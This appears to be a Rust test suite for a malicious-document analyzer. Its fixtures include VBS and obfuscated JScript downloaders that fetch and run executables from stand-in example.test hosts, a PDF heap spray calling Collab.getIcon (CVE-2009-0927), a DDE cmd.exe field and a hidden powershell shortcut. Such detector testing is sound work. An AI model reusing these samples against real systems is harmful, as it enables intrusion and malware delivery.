        (5, "<< /FT /Tx /T (b) /AA << /K << /S /JavaScript /JS (AFNumber_Keystroke(2, 0, 0, 0, \"\", true);) >> >> >>"),
        (6, "<< /FT /Tx /T (c) /AA << /F << /S /JavaScript /JS (AFNumber_Format(2, 0, 0, 0, \"\", true);) >> >> >>"),
        (7, "<< /FT /Tx /T (d) /AA << /C << /S /JavaScript /JS (AFSimple_Calculate(\"SUM\", new Array(\"a\", \"b\"));) >> >> >>"),
    ]);
    let report = scan("form.pdf", form);
    assert_eq!(report["triage"]["score"], 6);
    assert_eq!(report["triage"]["severity"], "medium");
}

#[test]
fn an_encrypted_pdf_is_opened_without_a_password_or_with_a_given_one() {
    let folder = folder("pdf_encrypted");
    let report_of = |name: &str, bytes: &[u8], password: Option<&str>| {
        let file = folder.join(format!("{name}.pdf"));
        fs::write(&file, bytes).unwrap();
        let reports = folder.join(name);
        let mut command = analyzer();
        command.arg(&file).arg("-o").arg(&reports);
        if let Some(password) = password {
            command.arg("--password").arg(password);
        }
        let output = command.output().unwrap();
        assert!(output.status.success(), "{}", text(&output));
        json(&saved(&reports, ".json")[0])
    };

    // These files were encrypted with another program. The first opens as it is.
    let open = report_of("open", include_bytes!("data/encrypted_aes_256.pdf"), None);
    assert_eq!(open["features"]["encryption"]["opened"], true);
    assert_eq!(open["features"]["encryption"]["password"], "");
    assert_eq!(
        open["features"]["click_targets"][0]["url"],
        "https://landing.example.test/square"
    );
    assert_eq!(
        open["document"]["urls"],
        serde_json::json!(["http://198.51.100.7/hidden-note"])
    );
    assert!(open["features"]["analysis_notes"]
        .as_array()
        .unwrap()
        .contains(&Value::from(
            "the file is encrypted and opens without a password: it was decrypted and read"
        )));

    // The second needs its password
    let locked = include_bytes!("data/encrypted_aes_256_password.pdf");
    let closed = report_of("closed", locked, None);
    assert_eq!(closed["features"]["encryption"]["opened"], false);
    assert_eq!(closed["features"]["click_targets"], serde_json::json!([]));
    assert!(closed["document"].is_null());
    let wrong = report_of("wrong", locked, Some("guess"));
    assert_eq!(wrong["features"]["encryption"]["opened"], false);
    let given = report_of("given", locked, Some("secret"));
    assert_eq!(given["features"]["encryption"]["opened"], true);
    assert_eq!(given["features"]["encryption"]["password"], "secret");
    assert_eq!(
        given["features"]["click_targets"][0]["url"],
        "https://landing.example.test/square"
    );
    assert_eq!(
        given["document"]["macros"][0]["name"],
        "JavaScript in object 8"
    );
}

#[test]
fn what_is_kept_out_of_sight_is_brought_out() {
    let folder = folder("out_of_sight");
    let report_of = |name: &str, data: &[u8], password: Option<&str>| {
        let file = folder.join(name);
        fs::write(&file, data).unwrap();
        let reports = folder.join(format!("{name}_reports"));
        let mut command = analyzer();
        command.arg(&file).arg("-o").arg(&reports);
        if let Some(password) = password {
            command.arg("--password").arg(password);
        }
        let output = command.output().unwrap();
        assert!(output.status.success(), "{}", text(&output));
        json(&saved(&reports, ".json")[0])
    };
    let ids = |report: &Value| -> Vec<String> {
        report["document"]["indicators"]
            .as_array()
            .unwrap()
            .iter()
            .map(|indicator| indicator["id"].as_str().unwrap().to_string())
            .collect()
    };

    // An archive that another program protected, alone and with its password
    let archive = include_bytes!("data/protected_aes_256.zip");
    let closed = report_of("closed.zip", archive, None);
    assert_eq!(ids(&closed), ["encrypted_archive"]);
    let opened = report_of("opened.zip", archive, Some("Sesame42!"));
    assert_eq!(ids(&opened), ["decrypted"]);
    assert_eq!(opened["document"]["embedded"][0]["name"], "note.txt");

    // A script in the encoded form of the Windows Script Host, as the Script Encoder of
    // Microsoft wrote it
    let encoded = report_of(
        "note.vbe",
        b"#@~^JQAAAA==@#@&K4b/,k/,L!dY,/G:\x7fPdO!wk9~Y\x7f/Y@#@&FQsAAA==^#~@",
        None,
    );
    assert_eq!(encoded["file_type"], "script");
    assert_eq!(ids(&encoded), ["encoded_script", "packed_text"]);
    assert_eq!(encoded["document"]["decoded"][0]["chain"], "encoded script");
    assert_eq!(
        encoded["document"]["decoded"][0]["text"],
        "\r\nThis is just some stupid test\r\n"
    );

    // A PDF whose script runs what an annotation holds
    let mut objects = vec![(1, "<< /Type /Catalog /Pages 2 0 R /OpenAction 5 0 R >>")];
    objects.extend(PAGES);
    objects.push((
        4,
        "<< /Type /Annot /Subtype /Text /Subj (app.launchURL\\('http://198.51.100.7/kept-in-a-note'\\);) >>",
    ));
    objects.push((
        5,
        "<< /S /JavaScript /JS (var a = this.getAnnots\\(0\\); eval\\(a[0].subject\\);) >>",
    ));
    let note = report_of("note.pdf", &pdf(&objects), None);
    assert!(ids(&note).contains(&"pdf_script_takes_text".to_string()));
    assert_eq!(
        note["document"]["urls"],
        serde_json::json!(["http://198.51.100.7/kept-in-a-note"])
    );
    assert_eq!(note["triage"]["severity"], "high");

    // A settings shortcut of Windows
    let shortcut = report_of(
        "open.SettingContent-ms",
        b"<?xml version=\"1.0\"?><PCSettings><SearchableContent><ApplicationInformation><DeepLink>powershell -w hidden -c calc</DeepLink></ApplicationInformation></SearchableContent></PCSettings>",
        None,
    );
    assert_eq!(shortcut["file_type"], "script");
    assert_eq!(ids(&shortcut)[0], "setting_content_command");
}

#[test]
fn the_compiled_form_of_macros_is_listed_when_asked_for() {
    let folder = folder("pcode");
    // A project that Excel compiled, inside a workbook
    let project =
        fs::read(Path::new(env!("CARGO_MANIFEST_DIR")).join("tests/data/pcode_project.bin"))
            .unwrap();
    let workbook = folder.join("book.xlsm");
    fs::write(
        &workbook,
        zip(&[
            ("[Content_Types].xml", b"<Types/>".as_slice()),
            ("xl/workbook.xml", b"<workbook/>".as_slice()),
            ("xl/vbaProject.bin", project.as_slice()),
        ]),
    )
    .unwrap();
    let run = |name: &str, more: &[&str]| {
        let reports = folder.join(name);
        let output = analyzer()
            .arg(&workbook)
            .arg("-o")
            .arg(&reports)
            .args(more)
            .output()
            .unwrap();
        assert!(output.status.success(), "{}", text(&output));
        json(&saved(&reports, ".json")[0])
    };

    // The source and the compiled form say the same: the compiled form is left out
    let plain = run("plain", &[]);
    let module = &plain["document"]["macros"][0];
    assert!(module["source"].as_str().unwrap().contains("Sub Macro1()"));
    assert!(module.get("pcode").is_none());
    let ids: Vec<&str> = plain["document"]["indicators"]
        .as_array()
        .unwrap()
        .iter()
        .map(|indicator| indicator["id"].as_str().unwrap())
        .collect();
    assert!(!ids.contains(&"vba_stomping"), "{ids:?}");

    // It is listed and saved when it is asked for
    let asked = run("asked", &["--pcode", "--extract"]);
    let listing = asked["document"]["macros"][0]["pcode"].as_str().unwrap();
    assert!(
        listing.contains("Line #6:\n\tLd a \n\tLitStr 0x0003 \"abc\"\n\tConcat \n\tSt myFunc \n")
    );
    assert_eq!(asked["triage"]["score"], plain["triage"]["score"]);
    let extracted = PathBuf::from(asked["extracted_to"].as_str().unwrap());
    let index = fs::read_to_string(extracted.join("index.txt")).unwrap();
    assert!(
        index.contains("pcode_01_xl_vbaProject_bin__Module1.txt\tcompiled form of the macro"),
        "{index}"
    );
    assert_eq!(
        fs::read_to_string(extracted.join("pcode_01_xl_vbaProject_bin__Module1.txt")).unwrap(),
        listing
    );
}

#[test]
fn files_of_a_folder_that_are_alike_are_grouped() {
    let folder = folder("alike");
    let script = |address: &str, name: &str| {
        format!(
            "' {name}\r\nDim shell, request, stream, target\r\nSet shell = CreateObject(\"WScript.Shell\")\r\ntarget = shell.ExpandEnvironmentStrings(\"%TEMP%\") & \"\\{name}.exe\"\r\nSet request = CreateObject(\"MSXML2.XMLHTTP\")\r\nrequest.Open \"GET\", \"{address}\", False\r\nrequest.Send\r\nSet stream = CreateObject(\"ADODB.Stream\")\r\nstream.Type = 1\r\nstream.Open\r\nstream.Write request.responseBody\r\nstream.SaveToFile target, 2\r\nshell.Run target, 0, False\r\n"
        )
    };
    fs::write(
        folder.join("one.vbs"),
        script("http://one.example.test/a.bin", "invoice"),
    )
    .unwrap();
    fs::write(
        folder.join("two.vbs"),
        script("https://two.example.test/x/y.dll", "order"),
    )
    .unwrap();
    fs::write(
        folder.join("three.vbs"),
        "Dim count\r\nFor count = 1 To 10\r\n  WScript.Echo \"line \" & count\r\nNext\r\nWScript.Echo \"http://one.example.test/a.bin\"\r\nWScript.Quit 0\r\n",
    )
    .unwrap();
    fs::write(
        folder.join("four.vbs"),
        "WScript.Echo \"nothing in common\"\r\n",
    )
    .unwrap();
    let reports = folder.join("reports");
    let output = analyzer()
        .arg("--batch-dir")
        .arg(&folder)
        .args(["--iocs", "-o"])
        .arg(&reports)
        .output()
        .unwrap();
    assert!(output.status.success(), "{}", text(&output));
    assert!(text(&output).contains("Groups of files that have something in common: 1"));

    let batch = saved(&reports, ".json")
        .into_iter()
        .map(|path| json(&path))
        .find(|report| report.get("similar_files").is_some())
        .unwrap();
    let groups = batch["similar_files"].as_array().unwrap();
    assert_eq!(groups.len(), 1, "{groups:?}");
    // One and two are the same script with other texts; three names the address of one
    assert_eq!(
        groups[0]["files"],
        serde_json::json!(["one.vbs", "three.vbs", "two.vbs"])
    );
    let shared = groups[0]["shared"].as_array().unwrap();
    let of = |kind: &str| shared.iter().find(|one| one["kind"] == kind).unwrap();
    assert_eq!(
        of("macro")["files"],
        serde_json::json!(["one.vbs", "two.vbs"])
    );
    assert_eq!(of("url")["value"], "http://one.example.test/a.bin");
    assert_eq!(
        of("url")["files"],
        serde_json::json!(["one.vbs", "three.vbs"])
    );

    // The report of a file has its fingerprints, and they add nothing to the score
    let one = saved(&reports, ".json")
        .into_iter()
        .map(|path| json(&path))
        .find(|report| {
            report["metadata"]["path"]
                .as_str()
                .is_some_and(|path| path.ends_with("one.vbs"))
        })
        .unwrap();
    let kinds: Vec<&str> = one["fingerprints"]
        .as_array()
        .unwrap()
        .iter()
        .map(|print| print["kind"].as_str().unwrap())
        .collect();
    assert_eq!(kinds, ["code_sketch", "macro", "url"]);
    let listed = fs::read_to_string(&saved(&reports, ".csv")[0]).unwrap();
    assert!(
        listed.contains(",fingerprint,http://one.example.test/a.bin,url"),
        "{listed}"
    );
    let summary = saved(&reports, ".txt")
        .into_iter()
        .map(|path| fs::read_to_string(path).unwrap())
        .find(|text| text.contains("Files That Have Something In Common"))
        .unwrap();
    assert!(summary.contains("Group 1 (3 files)"), "{summary}");
    assert!(
        summary.contains("  shared by 2: url http://one.example.test/a.bin"),
        "{summary}"
    );
}

#[test]
fn a_qr_code_in_a_picture_of_a_pdf_is_read() {
    let folder = folder("qr");
    let picture =
        fs::read(Path::new(env!("CARGO_MANIFEST_DIR")).join("tests/data/qr_code.jpg")).unwrap();
    let digits: String = picture.iter().map(|byte| format!("{byte:02x}")).collect();
    let stream = format!(
        "<< /Type /XObject /Subtype /Image /Width 148 /Height 148 /ColorSpace /DeviceRGB /BitsPerComponent 8 /Filter [/ASCIIHexDecode /DCTDecode] /Length {} >>\nstream\n{digits}>\nendstream",
        digits.len() + 1
    );
    let file = folder.join("notice.pdf");
    fs::write(
        &file,
        pdf(&[
            (1, "<< /Type /Catalog /Pages 2 0 R >>"),
            (2, "<< /Type /Pages /Kids [3 0 R] /Count 1 >>"),
            (3, "<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Resources << /XObject << /Q 4 0 R >> >> >>"),
            (4, &stream),
        ]),
    )
    .unwrap();
    let reports = folder.join("reports");
    let output = analyzer()
        .arg(&file)
        .arg("-o")
        .arg(&reports)
        .arg("--iocs")
        .output()
        .unwrap();
    assert!(output.status.success(), "{}", text(&output));
    let report = json(&saved(&reports, ".json")[0]);
    let address = "https://login.example.test/verify?id=7391";
    let indicator = &report["document"]["indicators"][0];
    assert_eq!(indicator["id"], "qr_code_url");
    assert_eq!(
        indicator["evidence"],
        serde_json::json!([format!("picture in object 4: {address}")])
    );
    assert_eq!(
        indicator["attack"],
        serde_json::json!([
            {"id": "T1566.002", "name": "Spearphishing Link"},
            {"id": "T1204.001", "name": "Malicious Link"}
        ])
    );
    // The address is among the URLs of the file, though it is nowhere in it as text
    assert_eq!(report["document"]["urls"], serde_json::json!([address]));
    assert!(report["triage"]["score"].as_i64().unwrap() >= 2);
    let listed = fs::read_to_string(&saved(&reports, ".csv")[0]).unwrap();
    assert!(listed.contains(&format!(",url,{address},")), "{listed}");
}

#[test]
fn rules_are_matched_and_techniques_are_named() {
    let folder = folder("rules");
    let script = folder.join("get.vbs");
    fs::write(
        &script,
        "a = \"htt\"\r\nb = \"p://one.exam\"\r\nc = a & b & \"ple.test/a.bin\"\r\nCreateObject(\"WScript.Shell\").Run c\r\n",
    )
    .unwrap();
    let rules = folder.join("own.yar");
    fs::write(
        &rules,
        r#"rule names_the_host {
            meta:
                description = "Names a host that is watched"
                weight = 9
            strings:
                $host = "one.example.test/a.bin"
            condition:
                $host
        }
        rule runs_a_shell { strings: $a = "wscript.shell" nocase condition: $a and filesize < 1MB }
        rule is_a_program { condition: uint16(0) == 0x5A4D }"#,
    )
    .unwrap();
    let run = |rules: Option<&Path>, name: &str| {
        let reports = folder.join(name);
        let mut command = analyzer();
        command.arg(&script).arg("-o").arg(&reports).arg("--iocs");
        if let Some(rules) = rules {
            command.arg("--rules").arg(rules);
        }
        let output = command.output().unwrap();
        (output, reports)
    };

    let (output, reports) = run(None, "without");
    assert!(output.status.success(), "{}", text(&output));
    let without = json(&saved(&reports, ".json")[0]);
    let (output, reports) = run(Some(&rules), "with");
    assert!(output.status.success(), "{}", text(&output));
    let with = json(&saved(&reports, ".json")[0]);

    // The host is nowhere in the file: the rule matches what the script builds
    let indicators = with["document"]["indicators"].as_array().unwrap();
    let of = |id: &str| indicators.iter().find(|indicator| indicator["id"] == id);
    let host = of("rule_names_the_host").unwrap();
    assert_eq!(host["weight"], 9);
    assert_eq!(
        host["description"],
        "The rule names_the_host matches: Names a host that is watched"
    );
    assert_eq!(
        host["evidence"],
        serde_json::json!(["unpacked text (resolved text): $host at 0x7"])
    );
    assert_eq!(
        of("rule_runs_a_shell").unwrap()["evidence"],
        serde_json::json!(["the file: $a at 0x4b"])
    );
    assert!(of("rule_is_a_program").is_none());
    assert_eq!(
        with["triage"]["score"].as_i64().unwrap(),
        without["triage"]["score"].as_i64().unwrap() + 9 + 5
    );
    // Nothing is saved next to the reports for the rules
    assert!(with["extracted_to"].is_null());

    // The techniques that the indicators stand for
    assert_eq!(
        without["triage"]["attack"],
        serde_json::json!([
            {"id": "T1027", "name": "Obfuscated Files or Information"},
            {"id": "T1059", "name": "Command and Scripting Interpreter"}
        ])
    );
    assert_eq!(
        without["document"]["indicators"][0]["attack"][0]["id"],
        "T1059"
    );
    let report = fs::read_to_string(&saved(&reports, ".txt")[0]).unwrap();
    assert!(report.contains("MITRE ATT&CK Techniques\n"), "{report}");
    assert!(report.contains("T1059 Command and Scripting Interpreter"));
    let iocs = fs::read_to_string(&saved(&reports, ".csv")[0]).unwrap();
    assert!(
        iocs.contains(",attack,T1027,Obfuscated Files or Information"),
        "{iocs}"
    );

    // Rules that are not read are refused before any file is looked at
    let broken = folder.join("broken.yar");
    fs::write(&broken, "import \"pe\"\nrule r { condition: pe.is_dll() }").unwrap();
    let (output, reports) = run(Some(&broken), "refused");
    assert_eq!(output.status.code(), Some(2));
    assert!(
        text(&output).contains("import is not read"),
        "{}",
        text(&output)
    );
    assert!(!reports.exists() || saved(&reports, ".json").is_empty());
}

/// Runs the program on one file with the given name and bytes, and gives its report.
fn report_of(folder: &Path, name: &str, bytes: &[u8]) -> Value {
    let file = folder.join(name);
    fs::write(&file, bytes).unwrap();
    let reports = folder.join(format!("{name}_reports"));
    let output = analyzer()
        .arg(&file)
        .arg("-o")
        .arg(&reports)
        .output()
        .unwrap();
    assert!(output.status.success(), "{name}: {}", text(&output));
    json(&saved(&reports, ".json")[0])
}

/// What an indicator of the document part of a report has as evidence.
fn evidence(report: &Value, id: &str) -> Vec<String> {
    report["document"]["indicators"]
        .as_array()
        .unwrap()
        .iter()
        .filter(|indicator| indicator["id"] == id)
        .flat_map(|indicator| indicator["evidence"].as_array().unwrap().clone())
        .map(|evidence| evidence.as_str().unwrap().to_string())
        .collect()
}

#[test]
fn a_file_of_two_kinds_is_read_as_both() {
    let folder = folder("two_kinds");
    let two_kinds = |report: &Value| evidence(report, "file_of_two_kinds");

    // A PDF that starts as another kind of file: a reader takes the mark of a PDF anywhere
    // in the first 1,024 bytes
    for (name, start, kind) in [
        ("a.rtf", &b"{\\rtf1 }\n"[..], "rtf"),
        (
            "b.eml",
            b"From: a@example.test\nTo: b@example.test\nSubject: x\n\n",
            "mime",
        ),
        ("c.html", b"<html><!--\n", "html"),
    ] {
        let mut bytes = start.to_vec();
        bytes.extend(harmful());
        let report = report_of(&folder, name, &bytes);
        assert_eq!(report["file_type"], kind);
        assert_eq!(
            two_kinds(&report),
            ["a PDF, by the mark in its first bytes"]
        );
        assert!(indicators(&report).contains(&"script_runs_program".to_string()));
        assert_eq!(report["triage"]["severity"], "high", "{name}");
    }
    // What starts as a ZIP file and has no file in it is read as the PDF that it is
    let mut bytes = b"PK\x03\x04".to_vec();
    bytes.extend([0u8; 60]);
    bytes.extend(harmful());
    assert_eq!(report_of(&folder, "d.pdf", &bytes)["file_type"], "pdf");

    // A PDF with a document after it, which Office reads from its end
    let mut bytes = harmless();
    bytes.extend(word_with_macros());
    let report = report_of(&folder, "e.docm", &bytes);
    assert_eq!(report["file_type"], "pdf");
    assert_eq!(
        two_kinds(&report),
        ["a ZIP file, by the directory at its end"]
    );
    assert!(indicators(&report).contains(&"vba_macros".to_string()));

    // An archive whose first file is a stored PDF is an archive and nothing else
    let report = report_of(&folder, "f.zip", &zip(&[("a.pdf", &harmless())]));
    assert_eq!(report["file_type"], "archive");
    assert_eq!(two_kinds(&report), Vec::<String>::new());
    // And an ordinary PDF is a PDF and nothing else
    assert!(report_of(&folder, "g.pdf", &harmless())["document"].is_null());

    // Script after other bytes, in a file that is named as an HTML application
    let application = b"<html><head><hta:application id=\"a\"/><script language=\"VBScript\">CreateObject(\"WScript.Shell\").Run \"calc\"</script></head></html>";
    let mut bytes = vec![0u8, 1, 2, 3, 0x89, b'P', b'N', b'G'];
    bytes.resize(700, 0);
    bytes.extend(application);
    let report = report_of(&folder, "h.hta", &bytes);
    assert_eq!(report["file_type"], "html");
    assert_eq!(
        two_kinds(&report),
        ["an HTML application, after 700 other bytes"]
    );
    assert!(indicators(&report).contains(&"html_runs_program".to_string()));

    // A page in UTF-16, a page after a long comment, and a page that is one by its name only
    let page = "<html><body><form action=\"http://example.test/x\"><input type=\"password\"></form></body></html>";
    let mut wide = vec![0xff, 0xfe];
    wide.extend(page.encode_utf16().flat_map(u16::to_le_bytes));
    let long = format!("<!--{}-->\r\n{page}", " filler".repeat(2000));
    let bare =
        "<p>Sign in</p><form action=\"http://example.test/x\"><input type=\"password\"></form>";
    for (name, bytes) in [
        ("i.html", wide.as_slice()),
        ("j.html", long.as_bytes()),
        ("k.htm", bare.as_bytes()),
    ] {
        let report = report_of(&folder, name, bytes);
        assert_eq!(report["file_type"], "html", "{name}");
        assert!(indicators(&report).contains(&"credential_form".to_string()));
        assert_eq!(two_kinds(&report), Vec::<String>::new());
    }
}

#[test]
fn a_zip_file_with_bytes_before_it_and_a_document_in_one_xml_file_are_read() {
    let folder = folder("containers");
    // Bytes before the ZIP file, and the first bytes of the file overwritten
    let mut before = vec![9u8; 500];
    before.extend(word_with_macros());
    let mut broken = word_with_macros();
    broken[..4].fill(0);
    for (name, bytes) in [("a.docm", &before), ("b.docm", &broken)] {
        let report = report_of(&folder, name, bytes);
        assert_eq!(report["file_type"], "ooxml", "{name}");
        assert!(indicators(&report).contains(&"vba_macros".to_string()));
        assert!(evidence(&report, "archive_ambiguity")
            .contains(&"the file does not start as a ZIP file starts".to_string()));
    }
    // An ordinary document has no such indicator
    let report = report_of(&folder, "c.docm", &word_with_macros());
    assert_eq!(evidence(&report, "archive_ambiguity"), Vec::<String>::new());

    // Two archives one after the other
    let mut two = zip(&[("run.vbs", b"CreateObject(\"WScript.Shell\").Run \"calc\"")]);
    let first = two.len() as u32;
    let mut second = zip(&[("readme.txt", b"nothing")]);
    let directory = second.len() - 22 - 46 - "readme.txt".len();
    second[directory + 42..directory + 46].copy_from_slice(&first.to_le_bytes());
    let end = second.len() - 22;
    second[end + 16..end + 20].copy_from_slice(&(first + directory as u32).to_le_bytes());
    two.extend(second);
    let report = report_of(&folder, "d.zip", &two);
    assert_eq!(report["file_type"], "archive");
    assert_eq!(
        evidence(&report, "archive_ambiguity"),
        ["run.vbs is not listed in the directory at the end"]
    );
    assert!(indicators(&report).contains(&"script_runs_program".to_string()));

    // A Word 2003 XML file is a document, whatever it is named
    let old = "<?xml version=\"1.0\"?><?mso-application progid=\"Word.Document\"?><w:wordDocument xmlns:w=\"http://schemas.microsoft.com/office/word/2003/wordml\"><w:body><w:p><w:r><w:instrText>DDEAUTO cmd.exe \"/c calc\"</w:instrText></w:r></w:p></w:body></w:wordDocument>";
    let report = report_of(&folder, "e.doc", old.as_bytes());
    assert_eq!(report["file_type"], "ooxml");
    assert_eq!(report["document"]["description"], "Word 2003 XML document");
    assert!(indicators(&report).contains(&"dde_field".to_string()));
}

/// A PDF of one page of 612 by 792 points with the given text, picture and links. A link is
/// its place on the page and its address.
fn page_with(text: &str, picture: bool, links: &[(&str, &str)]) -> Vec<u8> {
    let mut content = String::new();
    if picture {
        content += "q 400 0 0 200 100 400 cm /I Do Q\n";
    }
    content += &format!("BT /F1 12 Tf 72 700 Td ({text}) Tj ET");
    let content = format!(
        "<< /Length {} >>\nstream\n{content}\nendstream",
        content.len()
    );
    let annotations: String = (0..links.len())
        .map(|number| format!("{} 0 R ", 10 + number))
        .collect();
    let page = format!("<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Resources << /XObject << /I 5 0 R >> /Font << /F1 7 0 R >> >> /Contents 6 0 R /Annots [{annotations}] >>");
    let made: Vec<String> = links
        .iter()
        .map(|(place, address)| {
            format!("<< /Type /Annot /Subtype /Link /Rect [{place}] /A << /S /URI /URI ({address}) >> >>")
        })
        .collect();
    let mut objects = vec![
        (1, "<< /Type /Catalog /Pages 2 0 R >>"),
        (2, "<< /Type /Pages /Kids [3 0 R] /Count 1 >>"),
        (3, page.as_str()),
        (5, "<< /Type /XObject /Subtype /Image /Width 2 /Height 2 /ColorSpace /DeviceGray /BitsPerComponent 8 /Length 4 >>\nstream\nabcd\nendstream"),
        (6, content.as_str()),
        (7, "<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>"),
    ];
    for (number, link) in made.iter().enumerate() {
        objects.push((10 + number as u32, link.as_str()));
    }
    pdf(&objects)
}

#[test]
fn a_pdf_that_is_little_more_than_a_link_is_a_lure() {
    let folder = folder("pdf_lure_signs");
    let reason = |report: &Value| -> String {
        report["triage"]["reasons"]
            .as_array()
            .unwrap()
            .iter()
            .map(|reason| reason.as_str().unwrap().to_string())
            .find(|reason| reason.starts_with("The file is made like a lure"))
            .unwrap_or_default()
    };

    // A picture with a link over it, a few words, and a link shortener: all four signs
    let all = page_with(
        "VIEW DOCUMENT",
        true,
        &[("100 400 500 600", "https://bit.ly/3example")],
    );
    let report = report_of(&folder, "a.pdf", &all);
    assert_eq!(
        reason(&report),
        "The file is made like a lure, 4 of 4 signs: a link covers a picture; the text asks the reader to act (\"view document\"); the file shows 13 characters of text and its links go to bit.ly; a link goes through a link shortener or a free hosting service (bit.ly)"
    );
    assert_eq!(report["triage"]["severity"], "high");
    assert_eq!(report["features"]["layout"]["text"], "VIEW DOCUMENT");
    assert!(report["triage"]["attack"]
        .as_array()
        .unwrap()
        .iter()
        .any(|technique| technique["id"] == "T1204.001"));

    // A short letter with a small link: two signs, which is medium
    let letter = page_with(
        "Your account is on hold. Click here to confirm your details.",
        false,
        &[("72 650 200 664", "https://portal.example.test/confirm")],
    );
    let report = report_of(&folder, "b.pdf", &letter);
    assert!(reason(&report).starts_with("The file is made like a lure, 2 of 4 signs: the text asks the reader to act (\"click here\"); the file shows 60 characters"));
    assert_eq!(report["triage"]["severity"], "medium");

    // A page of text with a link in a line of it has none of the signs
    let ordinary = page_with(
        &"The committee met in March and agreed on the plan for the year. ".repeat(12),
        true,
        &[("72 690 200 702", "https://www.example.test/minutes")],
    );
    let report = report_of(&folder, "c.pdf", &ordinary);
    assert_eq!(reason(&report), "");
    assert_eq!(report["triage"]["severity"], "informational");
    assert_eq!(report["features"]["click_targets"], serde_json::json!([]));
}

/// A script that hides its code in the ways of the programs that are made for it: its
/// names are numbers, its text is in a table and is asked for by number, and the names
/// of the parts of objects are text.
fn hidden_script() -> String {
    let table = (0..40)
        .map(|n| format!("'w{n}'"))
        .collect::<Vec<_>>()
        .join(",");
    let calls: String = (0..25)
        .map(|n| {
            format!(
                "var _0x5a{n:02x}=_0x1b{n:02x}[_0x2c1e(0x{n:x})](_0x2c1e(0x{:x}));",
                n + 1
            )
        })
        .collect();
    format!(
        "var _0x4b37=[{table}];function _0x2c1e(_0x1a,_0x1b){{return _0x4b37[_0x1a-0x0];}}{calls}"
    )
}

#[test]
fn what_a_script_does_behind_a_loop_is_found_by_running_it_in_a_machine() {
    let folder = folder("run_script");
    // Each character of the code is kept as two hex digits with 7 added. A loop of the
    // script takes the 7 off again, and the script runs what comes out
    let code = "var s = new ActiveXObject('WScript.Shell'); \
        var x = new ActiveXObject('MSXML2.XMLHTTP'); \
        x.open('GET', 'http://files.example.test/a.exe', false); x.send(); \
        while (x.readyState < 4) { WScript.Sleep(100); } \
        s.Run('%TEMP%/a.exe', 0, false);";
    let hidden: String = code
        .bytes()
        .map(|byte| format!("{:02x}", byte + 7))
        .collect();
    let script = format!(
        "var d = \"{hidden}\";\nvar t = \"\";\nfor (var i = 0; i < d.length; i += 2) {{\n  t += String.fromCharCode(parseInt(d.substr(i, 2), 16) - 7);\n}}\nthis[\"ev\" + \"al\"](t);\n"
    );
    assert!(!script.contains("WScript") && !script.contains("XMLHTTP"));

    let report = report_of(&folder, "invoice.js", script.as_bytes());
    assert_eq!(report["file_type"], "script");
    let found = indicators(&report);
    assert!(found.contains(&"script_runs_program".to_string()));
    assert!(found.contains(&"script_downloads".to_string()));
    for indicator in ["script_runs_program", "script_downloads"] {
        assert!(evidence(&report, indicator)
            .iter()
            .all(|evidence| evidence
                .starts_with("what the script builds and asks for when it is run: ")));
    }
    assert_eq!(report["triage"]["severity"], "high");

    // The same script with nothing to run shows none of it
    let report = report_of(
        &folder,
        "plain.js",
        b"var d = \"41\";\nvar t = \"\";\nfor (var i = 0; i < d.length; i += 2) {\n  t += d.substr(i, 2);\n}\n",
    );
    assert!(!indicators(&report).contains(&"script_runs_program".to_string()));
}

#[test]
fn the_scripts_of_a_pdf_are_run_in_a_machine_and_what_they_build_is_reported() {
    let folder = folder("run_pdf_script");
    let with_script = |script: &str| {
        let mut objects = vec![(
            1,
            "<< /Type /Catalog /Pages 2 0 R /OpenAction 4 0 R >>".to_string(),
        )];
        objects.extend(
            PAGES
                .iter()
                .map(|(number, body)| (*number, body.to_string())),
        );
        objects.push((
            4,
            "<< /Type /Action /S /JavaScript /JS 5 0 R >>".to_string(),
        ));
        objects.push((
            5,
            format!(
                "<< /Length {} >>\nstream\n{script}\nendstream",
                script.len()
            ),
        ));
        let objects: Vec<(u32, &str)> = objects
            .iter()
            .map(|(number, body)| (*number, body.as_str()))
            .collect();
        pdf(&objects)
    };

    // The code fills memory and calls a function of the reader that was attacked. It is
    // kept as hex digits, and the script runs it by a name that it puts together
    let code = "var s = unescape('%u9090%u9090'); while (s.length < 8000000) { s += s; } Collab.getIcon(s + 'N.bundle');";
    let hidden: String = code.bytes().map(|byte| format!("{byte:02x}")).collect();
    let script = format!(
        "var d = '{hidden}'; var t = ''; for (var i = 0; i < d.length; i += 2) {{ t += String.fromCharCode(parseInt(d.substr(i, 2), 16)); }} if (app.viewerVersion >= 8) {{ app['ev' + 'al'](t); }}"
    );
    assert!(!script.contains("getIcon"));
    let report = report_of(&folder, "spray.pdf", &with_script(&script));
    let found = indicators(&report);
    for indicator in [
        "pdf_script_runs_built_code",
        "pdf_script_fills_memory",
        "pdf_script_exploited_call",
    ] {
        assert!(found.contains(&indicator.to_string()), "{indicator}");
    }
    assert!(evidence(&report, "pdf_script_runs_built_code")[0]
        .starts_with("the scripts when they are run: var s = unescape('%u9090%u9090');"));
    assert_eq!(
        evidence(&report, "pdf_script_exploited_call"),
        ["the code that the scripts put together: collab.geticon (CVE-2009-0927)"]
    );
    // The code is reported with the scripts
    assert!(report["document"]["macros"]
        .as_array()
        .unwrap()
        .iter()
        .any(
            |script| script["name"] == "code that the scripts of the PDF put together and run"
                && script["source"]
                    .as_str()
                    .unwrap()
                    .contains("Collab.getIcon")
        ));
    assert_eq!(report["triage"]["severity"], "high");

    // A script of a form, which sets a field and runs nothing that it built
    let report = report_of(
        &folder,
        "form.pdf",
        &with_script("var total = 0; for (var i = 1; i < 4; i++) { total += Number(this.getField('price' + i).value); } this.getField('total').value = util.printf('%.2f', total); eval('total = total + 0;');"),
    );
    assert!(!indicators(&report)
        .iter()
        .any(|indicator| indicator.starts_with("pdf_script_")));
}

#[test]
fn what_hides_the_code_of_a_script_is_told_technique_by_technique() {
    let folder = folder("hidden_script");
    let hidden = hidden_script();

    // A script file
    let report = report_of(&folder, "a.js", hidden.as_bytes());
    assert_eq!(report["file_type"], "script");
    assert_eq!(indicators(&report), ["js_made_names", "js_text_from_table"]);
    assert!(evidence(&report, "js_made_names")[0]
        .starts_with("the script: 54 names are numbers, such as _0x4b37, _0x2c1e, _0x1a"));
    assert_eq!(
        evidence(&report, "js_text_from_table"),
        ["the script: the script has a long list, and text is asked for by its number 50 times"]
    );
    assert_eq!(report["triage"]["severity"], "medium");
    assert!(report["triage"]["attack"]
        .as_array()
        .unwrap()
        .iter()
        .any(|technique| technique["id"] == "T1027"));

